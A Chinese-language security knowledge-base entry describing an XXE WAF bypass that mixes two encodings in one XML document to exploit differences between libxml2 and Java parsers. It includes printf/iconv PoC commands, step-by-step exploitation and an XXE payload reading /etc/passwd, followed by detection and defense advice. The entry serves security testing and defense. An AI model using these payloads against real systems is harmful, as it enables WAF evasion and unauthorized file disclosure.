---
id: web-generic-xxe-waf-mixed-encoding-parser-differential-bypass
title: XXE WAF 绕过：同一文档混用两种编码，利用 Java 与 libxml2 切换字符集的时机差制造解析器分歧
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-waf-mixed-encoding-parser-differential-bypass
tags:
- web
- xxe
- waf-bypass
- encoding-bypass
- parser-differential
- libxml2
- javax
- xml
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T14:43:21+08:00'
  notes: 已对照原文全文（方法四）及img04-07逐条核对四条printf/iconv构造：payload.8-16be.libxml.xml（libxml2有效）、payload.8-16be.java.xml（Java有效）、payload.16le-16be.libxml.xml（标记中途LE→BE）、payload.8-ebc.libxml.xml（UTF-8→EBCDIC）均与配图一致；Java在<?xml?>结束后切换与libxml2切换时机差异描述与原文一致。
url: /docs/web/generic/xxe/web-generic-xxe-waf-mixed-encoding-parser-differential-bypass/
draft: false
kb_aliases:
- XML 混合编码绕过 WAF
- 同一文档两种编码 XXE
- libxml2 Java 编码切换差异
- XML 解析器编码差异绕 WAF
- mixed encoding parser differential
---

## 一句话结论

当 `<?xml?>` 的 encoding 属性声明的字符集与文档开头字节实际使用的字符集不一致时，不同 XML 解析器切换编码的时点不同——Java（javax.xml.parsers）严格在 `<?xml?>` 结束之后切换，libxml2 可以在 encoding 属性值之后、或处理 `<?xml?>` 前后切换；利用这个分歧可以造出「WAF 侧解析器判无效而放行、后端解析器正常解析」的混合编码文档（libxml2 甚至接受在标记中途切换编码），让外部实体绕过 WAF 生效。

## 原理

- 文档的编码通常由首字节（BOM）或 `<?xml encoding=...?>` 指定，但两者可以互相矛盾：`<?xml?>` 可以在文档开头的字符集之外声明另一个字符集。此时一些解析器会在中途更改编码——文件开头是一组字符、其余是另一组编码。
- 不同解析器切换编码的时点不同：Java 的 `javax.xml.parsers` 严格在 `<?xml?>` 结束之后切换字符集；libxml2 可以在「执行 encoding 属性值之后」或「处理 `<?xml?>` 之前/之后」就切换。
- 因此可以构造出同一字节流在两类解析器下有效性相反的文档：
  - `payload.8-16be.java.xml`：`<?xml version="1.0" encoding="UTF-16BE"?>` 用单字节 ASCII 写，正文 `<r>test</r>` 用 UTF-16BE 编码（切换点在 `?>` 之后 → 对 Java 有效）；
  - `payload.8-16be.libxml.xml`：prolog 只写到 `<?xml version="1.0" encoding="UTF-16BE"`（不含 `?>`），`?><r>test</r>` 整体转 UTF-16BE，把切换点塞进 `<?xml?>` 内部（对 libxml2 有效）。
- libxml2 还接受更"离谱"的混合编码文档：开头 UTF-16LE、在 `<root` 标记中途切到 UTF-16BE 的 `payload.16le-16be.libxml.xml`；以及编码声明 `ebcdic-us`、正文以 EBCDIC 编码的 `payload.8-ebc.libxml.xml`（编码从 UTF-8 改为 EBCDIC）。
- 若 WAF 用 libxml2 预处理而后端是 Java 解析器（或相反），选「WAF 侧解析器判无效/解析不出 → 放行，后端解析器可接受」的形态，就能让 WAF 检查失效、外部实体在后端照常生效。
- 另外还存在同义编码名（如 UTF-32BE 与 UCS-4BE）以及「看似 UTF-8 的文档里写 `<?xml version="1.0" encoding="windows-1251"?>`」这类对 `<?xml?>` 初始部分兼容的写法可供进一步试探。

## 触发条件

- WAF 用 XML 解析器预处理请求，且该解析器与后端应用解析器实现不同（典型：WAF 基于 libxml2，后端为 Java javax.xml.parsers，或反之）；
- 后端解析器允许 DOCTYPE / 外部实体；
- 能构造出让 WAF 侧解析器报错或判无效、而后端解析器解析成功的混合编码字节流；
- 请求体可原样发送（`Content-Type: application/xml` / `text/xml`）。

## 利用步骤

1. 判断两侧解析器类型（报错文案、解析行为指纹），或按常见组合（WAF libxml2 / 后端 Java）直接试。
2. 用 `printf` + `iconv` 构造混合编码对照文档（见 PoC 四条命令），先确认哪种形态能让目标 WAF 放行。
3. 把测试正文 `<r>test</r>` 换成带 DOCTYPE/外部实体的 XXE 载荷，并让载荷落在「后端解析器可接受」的那一段编码里；prolog / 切换点保持同样构型。
4. 发送后观察是否绕过 WAF 并展开外部实体（回显文件内容或收到 OOB 回连）。

## PoC

```bash
# 1) 单字节 prolog + UTF-16BE 正文（切换点在 ?> 之后，对 Java 有效）
printf '%s' '<?xml version="1.0" encoding="UTF-16BE"?>' > payload.8-16be.java.xml
printf '%s' '<r>test</r>' | iconv -f utf-8 -t utf-16be >> payload.8-16be.java.xml

# 2) 切换点落到 <?xml?> 内部（对 libxml2 有效）
printf '%s' '<?xml version="1.0" encoding="UTF-16BE"' > payload.8-16be.libxml.xml
printf '%s' '?><r>test</r>' | iconv -f utf-8 -t utf-16be >> payload.8-16be.libxml.xml

# 3) libxml2 接受：标记中途由 UTF-16LE 切到 UTF-16BE
printf '%s' '<?xml version="1.0" encoding="UTF-16BE"?><roo' | iconv -f utf-8 -t utf-16le > payload.16le-16be.libxml.xml
printf '%s' 't>test</root>' | iconv -f utf-8 -t utf-16be >> payload.16le-16be.libxml.xml

# 4) libxml2 接受：编码从 UTF-8 改为 EBCDIC
printf '%s' '<?xml version="1.0" encoding="ebcdic-us"' > payload.8-ebc.libxml.xml
printf '%s' '?><r>test</r>' | iconv -f utf-8 -t ebcdic-us >> payload.8-ebc.libxml.xml
```

把 `<r>test</r>` 换成 `<!DOCTYPE msg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><msg>&xxe;</msg>` 即为实际利用文档；示例用 `<r>test</r>` 仅演示解析器接受度差异。

## 变体与关联

- 变体：同义编码名（UTF-32BE 与 UCS-4BE）；prolog 看起来是 UTF-8 而声明 `encoding="windows-1251"` 的兼容写法；把切换点选在 encoding 属性值之后、`<?xml?>` 之后、或标记中途。
- 关联：[[web-generic-xxe-utf16be-encoding-filter-bypass]]（整篇 UTF-16BE 编码绕过应用层关键字过滤）、[[web-generic-xxe-waf-exotic-encoding-bypass]]（单编码奇异编码绕过）、[[web-generic-xxe-waf-prolog-whitespace-padding-bypass]]。
- 边界：WAF 与后端用同一解析器/同款实现、WAF 完全不做 XML 解析而按字节拦截、WAF 对解析失败文档直接拒绝时无效；后端禁用 DTD/外部实体时自然也不成立。

## 检测与防御

- 最可靠：WAF 不解析这类文档——遇到非规范编码/混合编码的 XML 直接拒绝，而不是「解析失败就放行」；
- 若要用 XML 解析器预检，须与后端使用相同实现与相同配置，且对解析失败硬性拒绝；
- 校验 `<?xml?>` 编码声明与实际字节一致，只接受 UTF-8（或规范 UTF-16 且全文一种编码），拒绝编码声明在中途切换的文档；
- 应用侧：禁用 DOCTYPE 与外部实体；
- 检测：同一请求体内出现两种编码的字节模式；`encoding` 声明与实际首字节不符；解析器报「invalid byte sequence」等异常的请求。
